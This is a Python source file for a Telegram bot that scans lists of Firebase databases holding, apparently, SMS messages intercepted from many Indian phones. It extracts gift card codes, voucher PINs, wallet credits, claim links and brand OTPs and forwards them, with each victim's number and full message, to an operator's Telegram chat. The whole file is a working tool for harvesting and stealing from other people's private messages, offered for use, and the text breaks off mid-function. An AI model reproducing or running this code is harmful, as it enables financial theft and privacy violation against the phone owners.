import os
import re
import gc
import json
import time
import html
import hashlib
import threading
from collections import Counter
from datetime import datetime, timezone, timedelta
from concurrent.futures import ThreadPoolExecutor, as_completed
from http.server import BaseHTTPRequestHandler, HTTPServer

import requests
import telebot
from telebot import types

# ==================== HIDDEN ENV CONFIG (PUBLIC REPO & RENDER SAFE) ====================
TELEGRAM_BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "").strip()
DEFAULT_CLOUD_FB_URL = os.getenv("CLOUD_FB_URL", "").strip().rstrip("/")
PORT = int(os.getenv("PORT", "10000"))

PANELS_FILE = "fb.txt"
EXTRA_PANELS_FILE = "extra_panels.txt"
SETTINGS_FILE = "catcher_settings.json"
CAUGHT_LOG_FILE = "caught_rewards.txt"

IST = timezone(timedelta(hours=5, minutes=30))
SMS_WINDOW_LIMIT = 45
MAX_ACTIVE_DEVICES = 150000

DEFAULT_VIP_SENDERS = ["GYFTRR", "BGCITY", "BIGCTY", "BZPRIM", "WOHOO", "AMZNIN", "FLPKRT"]
DEFAULT_BLOCKED_SENDERS = [
    "DOMINO", "DOMINOS", "JUBLNT", "AIRINF", "AIRTEL", "JIO", "VI", "VODAFONE",
    "RUMMY", "MY11", "DREAM11", "JUNGLEE", "WINZO", "MPL", "POKER", "ZUPEE", "BETWAY"
]

PROMO_BLOCK_WORDS = (
    "adobe express", "months free", "free subscription", "unlock 12 months",
    "free trial", "wynk", "hotstar", "prime video", "sonyliv", "zee5", "spotify",
    "black friday", "sale is live", "% off", "flat rs", "per order",
    "order of rs", "to cart", "at checkout", "buy 1 get 1", "buy 1 medium",
    "sitewide", "happy hour coupon", "could be the lucky winner", "win rs.",
    "free cash", "order karein", "credit card", "personal loan", "low emi",
    "lakh available", "disbursal", "reply stop to opt out", "free pizza",
    "credits expire today", "order now", "shop now", "book now", "emi from",
    "recharge now", "data pack", "validity expires", "plan expires"
)

GIFT_CARD_WORDS = (
    "gift card", "gift code", "gift voucher", "e-gift", "egift",
    "voucher code", "reward code", "claimed reward", "supercoins",
    "supercoin", "team bigcity", "golddrop", "winning code", "gv code"
)

SITE_MONEY_WORDS = (
    "cashback credited", "wallet credited", "added to your wallet",
    "credited to your wallet", "bonus credited", "reward credited",
    "amazon pay balance", "flipkart gift", "super.money", "money credited"
)

STATE_LOCK = threading.RLock()
QUEUE_LOCK = threading.Lock()
TG_SEND_LOCK = threading.Lock()

CATCHER_RUNNING = False
SCANNER_THREAD_STARTED = False
FIRST_SCAN_SEEDED = False

ADMIN_CHAT_ID = None
USER_INPUT_STATE = {}
PENDING_VIP_BRAND = {}

SEEN_MSG_HASHES = set()
DEVICE_WATERMARKS = {}        # (panel_idx, dev_id) -> last_sms_key
PANEL_REGISTRY = []
PANEL_INDEX_MAP = {}
PANEL_NO_INDEX = set()
ACTIVE_DEVICES = {}           # dev_uid -> (panel_idx, msg_node, dev_id, phone_lbl, sms_cnt)
DEV_COOLDOWN = {}             # (panel_idx, dev_id) -> expire_ts
PANEL_META = {}
PANEL_SCHEMA_CACHE = {}

RECENT_REWARDS = []
SNIPE_LOGS = []
BLOCK_LOGS = []
TG_OUTBOX = []

STATS = {
    "scans": 0,
    "caught_t1": 0,
    "caught_t2": 0,
    "caught_t3": 0,
    "promo_blocked": 0,
    "low_val_skipped": 0,
    "bomber_skipped": 0,
    "total_panels": 0,
    "active_panels": 0,
    "sleep_panels": 0,
    "dead_panels": 0,
    "checked_devs": 0,
    "real_nums": 0,
    "id_devs": 0,
    "baseline_indexed": 0,
    "last_cloud_sync": "Never",
    "live_action": "Idle (Press Start Catcher)"
}

HTTP_SESSION = requests.Session()
_ADAPTER = requests.adapters.HTTPAdapter(pool_connections=150, pool_maxsize=150, max_retries=0)
HTTP_SESSION.mount("https://", _ADAPTER)
HTTP_SESSION.mount("http://", _ADAPTER)

def get_panel_id(base_url):
    idx = PANEL_INDEX_MAP.get(base_url)
    if idx is None:
        idx = len(PANEL_REGISTRY)
        PANEL_REGISTRY.append(base_url)
        PANEL_INDEX_MAP[base_url] = idx
    return idx

def get_ram_mb():
    try:
        with open("/proc/self/status", "r") as f:
            for ln in f:
                if ln.startswith("VmRSS:"):
                    return round(int(ln.split()[1]) / 1024.0, 1)
    except Exception:
        pass
    return 0.0

def ist_now():
    return datetime.now(IST)

def ist_str():
    return ist_now().strftime("%I:%M:%S %p IST")

def esc(val):
    return html.escape(str(val or ""))

def set_live_action(txt):
    STATS["live_action"] = str(txt)[:85]

def add_snipe_log(msg):
    line = f"[{ist_now().strftime('%H:%M:%S')}] {msg}"
    with STATE_LOCK:
        SNIPE_LOGS.append(line)
        if len(SNIPE_LOGS) > 40:
            del SNIPE_LOGS[:-40]

def add_block_log(sender, reason, snippet):
    clean_snip = re.sub(r"\s+", " ", str(snippet or ""))[:75]
    line = f"[{ist_now().strftime('%H:%M:%S')}] 🚫 {sender} ({reason}): {clean_snip}"
    with STATE_LOCK:
        BLOCK_LOGS.append(line)
        if len(BLOCK_LOGS) > 45:
            del BLOCK_LOGS[:-45]

def queue_tg_alert(chat_id, text):
    cid = chat_id or ADMIN_CHAT_ID
    if not cid:
        return
    with TG_SEND_LOCK:
        TG_OUTBOX.append((cid, text))
        if len(TG_OUTBOX) > 120:
            del TG_OUTBOX[:-120]
# ==================== SETTINGS, SCHEDULE & CLOUD SYNC ====================
def read_lines_set(path):
    if not os.path.exists(path):
        return set()
    with STATE_LOCK:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            return {ln.strip() for ln in f if ln.strip()}

def append_line(path, line):
    line = str(line).strip()
    if not line:
        return
    with STATE_LOCK:
        existing = read_lines_set(path)
        if line not in existing:
            with open(path, "a", encoding="utf-8") as f:
                f.write(line + "\n")

def load_settings():
    is_gh_env = bool(os.getenv("GITHUB_ENV_FLAG") or os.getenv("GITHUB_ACTIONS"))
    defaults = {
        "admin_chat_id": None,
        "env_profile": "github" if is_gh_env else "render",
        "scan_threads": 80 if is_gh_env else 14,
        "scan_sec": 0.3 if is_gh_env else 1.5,
        "min_sms": 1,
        "max_kb": 25000 if is_gh_env else 180,
        "min_val": 10,
        "big_val": 250,
        "mid_val": 50,
        "ghost_hours": 1.0,
        "dead_hours": 5.0,
        "schedule_enabled": True,     # Active 2:00 PM to 10:00 PM IST
        "sched_start_h": 14,
        "sched_end_h": 22,
        "watch_queries": [],
        "vip_senders": list(DEFAULT_VIP_SENDERS),
        "allow_samples": [],
        "block_samples": [],
        "blocked_senders": list(DEFAULT_BLOCKED_SENDERS),
        "cloud_fb_url": DEFAULT_CLOUD_FB_URL
    }
    if os.path.exists(SETTINGS_FILE):
        try:
            with STATE_LOCK:
                with open(SETTINGS_FILE, "r", encoding="utf-8") as f:
                    saved = json.load(f)
                if isinstance(saved, dict):
                    defaults.update(saved)
        except Exception:
            pass
    return defaults

def save_settings(cfg):
    with STATE_LOCK:
        with open(SETTINGS_FILE, "w", encoding="utf-8") as f:
            json.dump(cfg, f, indent=2)

def is_within_active_schedule(cfg=None):
    cfg = cfg or load_settings()
    if not cfg.get("schedule_enabled", True):
        return True
    sh = int(cfg.get("sched_start_h", 14)) % 24
    eh = int(cfg.get("sched_end_h", 22)) % 24
    h = ist_now().hour
    if sh == eh:
        return True
    if sh < eh:
        return sh <= h < eh
    return h >= sh or h < eh

def apply_env_profile(profile_name):
    cfg = load_settings()
    p = "github" if str(profile_name).lower().startswith("git") else "render"
    cfg["env_profile"] = p
    if p == "github":
        cfg["scan_threads"] = 80
        cfg["scan_sec"] = 0.3
        cfg["max_kb"] = 25000
    else:
        cfg["scan_threads"] = 14
        cfg["scan_sec"] = 1.5
        cfg["max_kb"] = 180
    save_settings(cfg)
    PANEL_SCHEMA_CACHE.clear()
    PANEL_META.clear()
    return cfg

def get_effective_tuning():
    cfg = load_settings()
    is_gh = (cfg.get("env_profile") == "github")
    max_th = 100 if is_gh else 24
    default_th = 80 if is_gh else 14
    return {
        "is_github": is_gh,
        "threads": max(6, min(max_th, int(cfg.get("scan_threads", default_th)))),
        "scan_sec": max(0.1, float(cfg.get("scan_sec", 0.3 if is_gh else 1.5))),
        "min_sms": max(1, int(cfg.get("min_sms", 1))),
        "max_bytes": max(80, int(cfg.get("max_kb", 25000 if is_gh else 180))) * 1024,
        "ghost_sec": max(60, int(float(cfg.get("ghost_hours", 1.0)) * 3600)),
        "dead_sec": max(300, int(float(cfg.get("dead_hours", 5.0)) * 3600)),
        "ram_limit_mb": 5600.0 if is_gh else 340.0,
        "yield_ms": 0.0 if is_gh else 0.025
    }

def enforce_ram_guard():
    t = get_effective_tuning()
    ram = get_ram_mb()
    if t["is_github"] and os.getenv("RENDER"):
        apply_env_profile("render")
        DEV_COOLDOWN.clear()
        gc.collect()
        queue_tg_alert(ADMIN_CHAT_ID, f"⚠️ <b>Render Container Detected ({ram}MB):</b> Auto-switched to <code>RENDER (512MB)</code>!")
        return get_ram_mb()

    if ram > t["ram_limit_mb"]:
        PANEL_SCHEMA_CACHE.clear()
        if len(DEV_COOLDOWN) > 15000:
            DEV_COOLDOWN.clear()
        if len(SEEN_MSG_HASHES) > 25000:
            with QUEUE_LOCK:
                SEEN_MSG_HASHES.clear()
        gc.collect()
    return get_ram_mb()

def get_cloud_fb_url():
    return (load_settings().get("cloud_fb_url") or DEFAULT_CLOUD_FB_URL).strip().rstrip("/")

def _normalize_fb_base_url(raw):
    s = str(raw or "").strip()
    if not s.lower().startswith("http"):
        return None
    s = s.split("?")[0].split("#")[0].rstrip("/")
    if s.lower().endswith(".json"):
        s = s[:-5].rstrip("/")
    m = re.match(r"^(https?://[^/]+)", s, re.IGNORECASE)
    return m.group(1).lower() if m else s

def load_panel_urls():
    urls, seen = [], set()
    for path in (PANELS_FILE, EXTRA_PANELS_FILE):
        if os.path.exists(path):
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    for tok in re.split(r"[\s,;]+", line.strip()):
                        u = _normalize_fb_base_url(tok)
                        if u and u not in seen:
                            seen.add(u)
                            urls.append(u)
    return urls

def sync_to_cloud(force_panels=False):
    fb_url = get_cloud_fb_url()
    if not fb_url:
        return False
    try:
        local_panels = sorted(read_lines_set(EXTRA_PANELS_FILE))
        payload = {
            "settings": load_settings(),
            "recent_rewards": RECENT_REWARDS[-50:],
            "updated_at": ist_str()
        }
        if local_panels or force_panels:
            payload["extra_panels"] = local_panels
        r = HTTP_SESSION.patch(f"{fb_url}/universal_catcher_backup.json", json=payload, timeout=(3, 8))
        if r.status_code == 200:
            STATS["last_cloud_sync"] = ist_str()
            return True
    except Exception:
        pass
    return False

def restore_from_cloud():
    global ADMIN_CHAT_ID
    fb_url = get_cloud_fb_url()
    if not fb_url:
        return False
    try:
        r = HTTP_SESSION.get(f"{fb_url}/universal_catcher_backup.json", timeout=(3, 8))
        if r.status_code != 200:
            return False
        data = r.json()
        if not isinstance(data, dict):
            return False
        if isinstance(data.get("settings"), dict):
            cfg = load_settings()
            is_gh_env = bool(os.getenv("GITHUB_ENV_FLAG") or os.getenv("GITHUB_ACTIONS"))
            saved = dict(data["settings"])
            if is_gh_env:
                saved["env_profile"] = "github"
                saved["scan_threads"] = max(60, int(saved.get("scan_threads", 80)))
                saved["max_kb"] = 25000
            elif os.getenv("RENDER"):
                saved["env_profile"] = "render"
                saved["scan_threads"] = min(20, int(saved.get("scan_threads", 14)))
                saved["max_kb"] = 180
            cfg.update(saved)
            save_settings(cfg)
            if cfg.get("admin_chat_id"):
                ADMIN_CHAT_ID = int(cfg["admin_chat_id"])
        for u in data.get("extra_panels", []):
            append_line(EXTRA_PANELS_FILE, u)
        if isinstance(data.get("recent_rewards"), list):
            RECENT_REWARDS[:] = data["recent_rewards"][-50:]
        STATS["last_cloud_sync"] = ist_str()
        return True
    except Exception:
        return False
# ==================== STRICT INDIAN DLT, GIFT CARD & SITE CREDIT CLASSIFIER ====================
AMOUNT_REGEX = re.compile(
    r"(?:inr|rs\.?|₹|worth)\s*[:\-]?\s*(\d{1,6}(?:,\d{3})*(?:\.\d{1,2})?)",
    re.IGNORECASE
)
CODE_REGEX = re.compile(
    r"(?:code|voucher|pin|coupon)\s*(?:is|:|\-)?\s*([A-Z0-9]{4,6}(?:\-[A-Z0-9]{4,6}){1,3}|\b[A-Z0-9]{8,16}\b)",
    re.IGNORECASE
)
URL_REGEX = re.compile(r"(https?://[^\s<>\"']+)", re.IGNORECASE)
DOMAIN_REGEX = re.compile(r"https?://(?:www\.)?([a-zA-Z0-9\-\.]+)", re.IGNORECASE)
DLT_HEADER_REGEX = re.compile(r"^[A-Z]{2}\-[A-Z0-9]{4,8}\-[ST]$")

def make_sample_signature(text):
    words = [
        w for w in re.findall(r"[a-zA-Z]{4,14}", str(text).lower())
        if w not in ("dear", "your", "here", "from", "with", "code", "gift", "card", "http", "https", "www", "india")
    ]
    return " ".join(words[:4]).strip()

def extract_inr_amount(body):
    vals = []
    for m in AMOUNT_REGEX.finditer(body):
        try:
            v = float(m.group(1).replace(",", ""))
            if v > 0:
                vals.append(v)
        except Exception:
            pass
    return max(vals) if vals else None

def extract_reward_artifacts(body):
    codes = []
    for m in CODE_REGEX.finditer(body):
        c = m.group(1).strip().upper()
        if any(ch.isalpha() for ch in c) and any(ch.isdigit() for ch in c):
            if c not in codes:
                codes.append(c)
    if not codes:
        for m in re.findall(r"\b([A-Z0-9]{4}\-[A-Z0-9]{4,6}\-[A-Z0-9]{4})\b", body.upper()):
            if m not in codes:
                codes.append(m)
        for m in re.findall(r"\b([A-Z0-9]{12})\b", body.upper()):
            if any(ch.isalpha() for ch in m) and any(ch.isdigit() for ch in m) and m not in codes:
                codes.append(m)
    links = URL_REGEX.findall(body)
    return codes[:3], links[:2]

def classify_brand_sms(sender, body, cfg):
    if not body or len(str(body).strip()) < 10:
        return "IGNORE", 0, None, [], [], "Too short"

    snd = str(sender or "").strip().upper()
    txt = str(body).strip()
    low = txt.lower()

    # 1. Block normal phone numbers (+91/10-digit), TRAI -P promos & foreign senders (e.g. etisalatINF)
    if not DLT_HEADER_REGEX.match(snd):
        return "PROMO", 0, None, [], [], f"Non-DLT:{snd or 'NUM'}"

    # 2. Skip Login OTPs (including GyFTR/BigCity OTPs), bank alerts & gift card spend alerts
    if re.search(r"\b(otp|one time password|verification code)\b", low) or any(
        w in low for w in ("debited", "credited to a/c", "avl bal", "upi ref", "payment of rs", "using flipkart gift card")
    ):
        return "IGNORE", 0, None, [], [], "OTP/Bank/Spent"

    # 3. User-trained Block Samples
    for b_pat in cfg.get("block_samples", []):
        if b_pat and b_pat.lower() in low:
            return "PROMO", 0, None, [], [], f"BlockSample:{b_pat[:18]}"

    # 4. Strict Blocked Senders (Domino's, Airtel, Jio, Rummy, etc.)
    blk_list = [b.strip().upper() for b in cfg.get("blocked_senders", DEFAULT_BLOCKED_SENDERS) if b.strip()]
    if any(b in snd for b in blk_list):
        return "PROMO", 0, None, [], [], f"BlockedSender:{snd}"

    # 5. Telecom / Free Trial / Subscription / Discount Spam Blocker
    for pw in PROMO_BLOCK_WORDS:
        if pw in low:
            if ("FLPKRT" in snd or "FLIPKART" in snd) and ("supercoin" in low or "gift voucher" in low):
                break
            return "PROMO", 0, None, [], [], f"PromoWord:{pw}"

    vip_list = [v.strip().upper() for v in cfg.get("vip_senders", DEFAULT_VIP_SENDERS) if v.strip()]
    allow_pats = [p.strip().lower() for p in cfg.get("allow_samples", []) if p.strip()]

    is_vip = any(v in snd for v in vip_list)
    is_allow_sample = any(p in low for p in allow_pats)
    has_gift = any(gw in low for gw in GIFT_CARD_WORDS)
    has_site_money = any(mw in low for mw in SITE_MONEY_WORDS)

    if "FLPKRT" in snd or "FLIPKART" in snd:
        if not (has_gift or has_site_money or "fkrt.it" in low or is_allow_sample):
            return "IGNORE", 0, None, [], [], "Flipkart Order/Delivery"

    if not (is_vip or is_allow_sample or has_gift or has_site_money):
        return "IGNORE", 0, None, [], [], "Not GiftCard/SiteMoney"

    codes, links = extract_reward_artifacts(txt)
    if not is_vip and not is_allow_sample and not codes and not links:
        return "PROMO", 0, None, [], [], "No Code/Claim Link"

    amt = extract_inr_amount(txt)
    min_v = float(cfg.get("min_val", 10))
    if amt is not None and amt < min_v:
        return "LOW_VAL", 0, amt, [], [], f"LowVal:₹{amt:g}"

    big_v = float(cfg.get("big_val", 250))
    mid_v = float(cfg.get("mid_val", 50))
    if amt is not None and amt >= big_v:
        tier = 1
    elif amt is not None and amt >= mid_v:
        tier = 2
    else:
        tier = 3

    tag = "SiteMoney" if has_site_money else "GiftCard"
    return "CAUGHT", tier, amt, codes, links, tag

def format_tier_alert(tier, sender, phone, panel_url, amt, codes, links, full_body):
    if tier == 1:
        header = "🚨🔴 <b>HIGH VALUE GIFT / CREDIT!</b> 🔴🚨"
    elif tier == 2:
        header = "🟡⭐ <b>MID-VALUE GIFT / VOUCHER!</b> ⭐🟡"
    else:
        header = "🟢🎁 <b>GIFT CARD / SITE CREDIT CAUGHT!</b> 🎁🟢"

    val_line = f"💰 <b>Value:</b> <code>₹{amt:g}</code>\n" if amt is not None else ""
    code_line = f"🎟️ <b>Code(s):</b> <code>{esc(', '.join(codes))}</code>\n" if codes else ""
    link_line = f"🔗 <b>Link:</b> {esc(links[0])}\n" if links else ""
    short_p = panel_url.replace("https://", "").split(".")[0]

    return (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🏷️ <b>Sender:</b> <code>{esc(sender)}</code>\n"
        f"📱 <b>Device/Num:</b> <code>{esc(phone)}</code> | 📡 <code>{esc(short_p)}</code>\n"
        f"{val_line}{code_line}{link_line}"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📩 <b>Full Original SMS:</b>\n"
        f"<code>{esc(full_body[:1500])}</code>"
    )
# ==================== ALL-DEVICE SCANNER, LIVE WATCHER & TOP SITES ====================
def norm_phone(val):
    if val is None or isinstance(val, (dict, list, bool)):
        return None
    digits = re.sub(r"\D", "", str(val))
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    if len(digits) == 12 and digits.startswith("91") and digits[2] in "6789":
        return digits[2:]
    if len(digits) == 11 and digits.startswith("0") and digits[1] in "6789":
        return digits[1:]
    return None

def infer_owner_from_msgs(dev_msgs):
    if not isinstance(dev_msgs, dict):
        return None
    for m in list(dev_msgs.values())[-SMS_WINDOW_LIMIT:]:
        if not isinstance(m, dict):
            continue
        for fld in ("to", "receiver", "recipient", "sim_number", "simNumber", "phone", "mobile"):
            p = norm_phone(m.get(fld))
            if p:
                return p
    return None

def _fb_get_capped(url, max_bytes=184320, timeout=(1.5, 4.0)):
    r = None
    try:
        r = HTTP_SESSION.get(url, timeout=timeout, stream=True)
        st = r.status_code
        if st != 200:
            r.close()
            return st, None, False
        chunks = []
        total = 0
        for ch in r.iter_content(chunk_size=65536):
            if not ch:
                continue
            total += len(ch)
            if total > max_bytes:
                r.close()
                del chunks
                return 200, None, True
            chunks.append(ch)
        raw = b"".join(chunks)
        del chunks
        if not raw or raw.strip() == b"null":
            return 200, None, False
        data = json.loads(raw.decode("utf-8", errors="ignore"))
        del raw
        return 200, data, False
    except Exception:
        if r is not None:
            try:
                r.close()
            except Exception:
                pass
        return 0, None, False

def _parse_dev_dict_fast(p_idx, msg_node, dev_id, dev_msgs, tuning, cfg):
    if not isinstance(dev_msgs, dict) or len(dev_msgs) < tuning["min_sms"]:
        DEV_COOLDOWN[(p_idx, dev_id)] = time.time() + tuning["ghost_sec"]
        return None, None, [], [], 0, 0

    items = list(dev_msgs.items())[-SMS_WINDOW_LIMIT:]
    newest_key = str(items[-1][0])
    wm_key = (p_idx, dev_id)
    prev_last = DEVICE_WATERMARKS.get(wm_key)

    phone_lbl = norm_phone(dev_id) or infer_owner_from_msgs(dev_msgs) or f"ID:{dev_id[:12]}"
    dev_uid = f"{p_idx}:{dev_id}"
    dev_tp = (p_idx, msg_node, dev_id, phone_lbl, len(items))

    if prev_last == newest_key:
        return dev_uid, dev_tp, [], [], 0, 0

    if prev_last is not None:
        new_slice = []
        found = False
        for k, v in items:
            if found:
                new_slice.append((k, v))
            elif str(k) == prev_last:
                found = True
        scan_items = new_slice if found else items
    else:
        scan_items = items

    DEVICE_WATERMARKS[wm_key] = newest_key

    base_url = PANEL_REGISTRY[p_idx]
    watch_qs = [q.strip().lower() for q in cfg.get("watch_queries", []) if q.strip()]
    hits, watch_hits = [], []
    promo_cnt, low_cnt = 0, 0

    for _, m in scan_items:
        if not isinstance(m, dict):
            continue
        sender = str(m.get("sender") or m.get("address") or m.get("from") or "").strip()
        body = str(m.get("message") or m.get("body") or m.get("text") or "").strip()
        if not body:
            continue

        if watch_qs:
            blob = f"{sender} {phone_lbl} {dev_id} {body}".lower()
            for wq in watch_qs:
                if wq in blob:
                    watch_hits.append((wq, sender, phone_lbl, base_url, body))
                    break

        verdict, tier, amt, codes, links, reason = classify_brand_sms(sender, body, cfg)
        if verdict in ("PROMO", "LOW_VAL"):
            if verdict == "PROMO":
                promo_cnt += 1
            else:
                low_cnt += 1

            # Sirf Gift Card, Voucher, Reward Code ya Credit related SMS hi Block Logs mein dikhayein
            low_b = body.lower()
            is_reward_related = any(
                kw in low_b for kw in ("gift", "voucher", "reward", "code", "cashback", "credit", "supercoin", "bigcity", "gyftr")
            )
            if is_reward_related:
                if verdict == "LOW_VAL":
                    short_why = f"<₹{int(cfg.get('min_val', 10))} Value (₹{amt:g})"
                elif reason.startswith("Non-DLT"):
                    short_why = "Non-DLT / Fake Sender"
                elif reason.startswith("BlockedSender"):
                    short_why = "Blocked Brand Sender"
                else:
                    short_why = reason
                add_block_log(sender or "NUM", short_why, body)
        elif verdict == "CAUGHT":
            hits.append((tier, sender, phone_lbl, base_url, amt, codes, links, body))

    return dev_uid, dev_tp, hits, watch_hits, promo_cnt, low_cnt

def scan_entire_panel_github(base_url, tuning, cfg):
    now = time.time()
    meta = PANEL_META.get(base_url)
    if meta:
        st_prev = meta.get("state")
        if st_prev == "dead" and (now - meta.get("ts", 0)) < tuning["dead_sec"]:
            return "dead", {}, [], [], 0, 0, 0
        if st_prev == "sleep" and (now - meta.get("ts", 0)) < tuning["ghost_sec"]:
            return "sleep", {}, [], [], 0, 0, 0

    schema = PANEL_SCHEMA_CACHE.get(base_url)
    msg_node = schema.get("msg_node") if (schema and (now - schema.get("ts", 0)) < tuning["ghost_sec"]) else None

    if not msg_node:
        code, shallow, _ = _fb_get_capped(f"{base_url}/.json?shallow=true", max_bytes=262144, timeout=(1.5, 2.5))
        if code in (401, 403, 404):
            PANEL_META[base_url] = {"state": "dead", "ts": now}
            return "dead", {}, [], [], 0, 0, 0
        if not isinstance(shallow, dict) or not shallow:
            PANEL_META[base_url] = {"state": "sleep", "ts": now}
            return "sleep", {}, [], [], 0, 0, 0
        keys_low = {k.lower(): k for k in shallow.keys()}
        msg_node = next((keys_low[c] for c in ("messages", "sms", "all_sms", "inbox") if c in keys_low), None)
        if not msg_node:
            PANEL_META[base_url] = {"state": "sleep", "ts": now}
            return "sleep", {}, [], [], 0, 0, 0

    code_m, all_devs_map, too_big = _fb_get_capped(
        f"{base_url}/{msg_node}.json",
        max_bytes=tuning["max_bytes"],
        timeout=(2.0, 6.0)
    )
    if code_m in (401, 403, 404):
        PANEL_META[base_url] = {"state": "dead", "ts": now}
        return "dead", {}, [], [], 0, 0, 0
    if too_big:
        PANEL_META[base_url] = {"state": "dead", "ts": now}
        return "dead", {}, [], [], 1, 0, 0
    if not isinstance(all_devs_map, dict) or not all_devs_map:
        PANEL_META[base_url] = {"state": "sleep", "ts": now}
        return "sleep", {}, [], [], 0, 0, 0

    all_dids = [str(d) for d in all_devs_map.keys() if not str(d).startswith("__")]
    prioritized = [d for d in all_dids if norm_phone(d)] + [d for d in all_dids if not norm_phone(d)]
    PANEL_SCHEMA_CACHE[base_url] = {"msg_node": msg_node, "devs": prioritized[:150], "ts": now}

    p_idx = get_panel_id(base_url)
    devs_out = {}
    hits_out, watch_out = [], []
    pr_tot, lw_tot = 0, 0

    for raw_did, dev_msgs in all_devs_map.items():
        did = str(raw_did)
        if did.startswith("__") or DEV_COOLDOWN.get((p_idx, did), 0) > now:
            continue
        duid, dev_tp, hits, w_hits, pr, lw = _parse_dev_dict_fast(p_idx, msg_node, did, dev_msgs, tuning, cfg)
        pr_tot += pr
        lw_tot += lw
        if duid and dev_tp:
            devs_out[duid] = dev_tp
        hits_out.extend(hits)
        watch_out.extend(w_hits)

    if not devs_out and not hits_out:
        PANEL_META[base_url] = {"state": "sleep", "ts": now}
        return "sleep", {}, [], [], 0, pr_tot, lw_tot

    PANEL_META[base_url] = {"state": "active", "ts": now}
    return "active", devs_out, hits_out, watch_out, 0, pr_tot, lw_tot

def _fetch_last_window(base_url, msg_node, dev_id, max_bytes=184320):
    p_idx = get_panel_id(base_url)
    if p_idx not in PANEL_NO_INDEX:
        q_url = f'{base_url}/{msg_node}/{dev_id}.json?orderBy="$key"&limitToLast={SMS_WINDOW_LIMIT}'
        code, data, too_big = _fb_get_capped(q_url, max_bytes=max_bytes, timeout=(1.4, 2.5))
        if too_big:
            return "BOMBER"
        if code == 200 and isinstance(data, dict):
            return data
        if code == 400:
            PANEL_NO_INDEX.add(p_idx)
        elif code != 200:
            return None

    _, full_d, too_big2 = _fb_get_capped(f"{base_url}/{msg_node}/{dev_id}.json", max_bytes=max_bytes, timeout=(1.4, 2.8))
    if too_big2:
        return "BOMBER"
    if isinstance(full_d, dict):
        return dict(list(full_d.items())[-SMS_WINDOW_LIMIT:])
    return None

def discover_panel_targets(base_url, tuning):
    now = time.time()
    meta = PANEL_META.get(base_url)
    if meta:
        st_prev = meta.get("state")
        if st_prev == "dead" and (now - meta.get("ts", 0)) < tuning["dead_sec"]:
            return "dead", []
        if st_prev == "sleep" and (now - meta.get("ts", 0)) < tuning["ghost_sec"]:
            return "sleep", []

    schema = PANEL_SCHEMA_CACHE.get(base_url)
    if not schema or "devs" not in schema or (now - schema.get("ts", 0)) > tuning["ghost_sec"]:
        code, shallow, _ = _fb_get_capped(f"{base_url}/.json?shallow=true", max_bytes=131072, timeout=(1.4, 2.2))
        if code in (401, 403, 404):
            PANEL_META[base_url] = {"state": "dead", "ts": now}
            return "dead", []
        if not isinstance(shallow, dict) or not shallow:
            PANEL_META[base_url] = {"state": "sleep", "ts": now}
            return "sleep", []

        keys_low = {k.lower(): k for k in shallow.keys()}
        msg_node = next((keys_low[c] for c in ("messages", "sms", "all_sms", "inbox") if c in keys_low), None)
        if not msg_node:
            PANEL_META[base_url] = {"state": "sleep", "ts": now}
            return "sleep", []

        code_m, dev_keys_map, _ = _fb_get_capped(f"{base_url}/{msg_node}.json?shallow=true", max_bytes=262144, timeout=(1.4, 2.5))
        if code_m in (401, 403, 404):
            PANEL_META[base_url] = {"state": "dead", "ts": now}
            return "dead", []
        if not isinstance(dev_keys_map, dict) or not dev_keys_map:
            PANEL_META[base_url] = {"state": "sleep", "ts": now}
            return "sleep", []

        all_dids = [str(d) for d in dev_keys_map.keys() if not str(d).startswith("__")]
        prioritized = [d for d in all_dids if norm_phone(d)] + [d for d in all_dids if not norm_phone(d)]
        schema = {"msg_node": msg_node, "devs": prioritized[:120], "ts": now}
        PANEL_SCHEMA_CACHE[base_url] = schema

    p_idx = get_panel_id(base_url)
    t_devs = [d for d in (schema.get("devs") or []) if DEV_COOLDOWN.get((p_idx, d), 0) <= now]
    if not t_devs:
        PANEL_META[base_url] = {"state": "sleep", "ts": now}
        return "sleep", []

    PANEL_META[base_url] = {"state": "active", "ts": now}
    return "active", [(p_idx, schema["msg_node"], did) for did in t_devs]

def process_device_window(task, tuning, cfg):
    p_idx, msg_node, dev_id = task
    base_url = PANEL_REGISTRY[p_idx]
    dev_msgs = _fetch_last_window(base_url, msg_node, dev_id, max_bytes=tuning["max_bytes"])
    if dev_msgs == "BOMBER":
        DEV_COOLDOWN[(p_idx, dev_id)] = time.time() + tuning["dead_sec"]
        return None, None, [], [], 1, 0, 0
    duid, dev_tp, hits, w_hits, pr, lw = _parse_dev_dict_fast(p_idx, msg_node, dev_id, dev_msgs, tuning, cfg)
    return duid, dev_tp, hits, w_hits, 0, pr, lw

def analyze_top_reward_sites(max_panels=140):
    cfg = load_settings()
    urls = load_panel_urls()[:max_panels]
    site_counts = Counter()
    site_samples = {}
    sample_otps = []

    def _scan_one(u):
        schema = PANEL_SCHEMA_CACHE.get(u)
        msg_node = schema.get("msg_node") if schema else "messages"
        code, data, _ = _fb_get_capped(f"{u}/{msg_node}.json", max_bytes=1500000, timeout=(1.5, 3.5))
        if code != 200 or not isinstance(data, dict):
            return [], []
        local_hits, local_otps = [], []
        for raw_did, msgs in list(data.items())[:40]:
            if not isinstance(msgs, dict):
                continue
            ph = norm_phone(raw_did) or str(raw_did)[:12]
            for _, m in list(msgs.items())[-25:]:
                if not isinstance(m, dict):
                    continue
                snd = str(m.get("sender") or m.get("address") or "").strip().upper()
                bd = str(m.get("message") or m.get("body") or m.get("text") or "").strip()
                if not bd or not DLT_HEADER_REGEX.match(snd):
                    continue
                low = bd.lower()
                if ("otp" in low or "verification code" in low) and len(local_otps) < 2:
                    if any(b in low for b in ("flipkart", "amazon", "bigcity", "gyftr", "paytm", "myntra", "swiggy", "zomato", "super.money")):
                        local_otps.append((snd, ph, bd[:160]))
                verdict, tier, amt, codes, links, _ = classify_brand_sms(snd, bd, cfg)
                if verdict == "CAUGHT":
                    dom_m = DOMAIN_REGEX.search(bd)
                    site_key = dom_m.group(1).lower() if dom_m else (snd.split("-")[1] if "-" in snd else snd)
                    local_hits.append((site_key, snd, ph, bd[:220]))
        return local_hits, local_otps

    with ThreadPoolExecutor(max_workers=24) as ex:
        for h_list, o_list in ex.map(_scan_one, urls):
            for sk, snd, ph, snip in h_list:
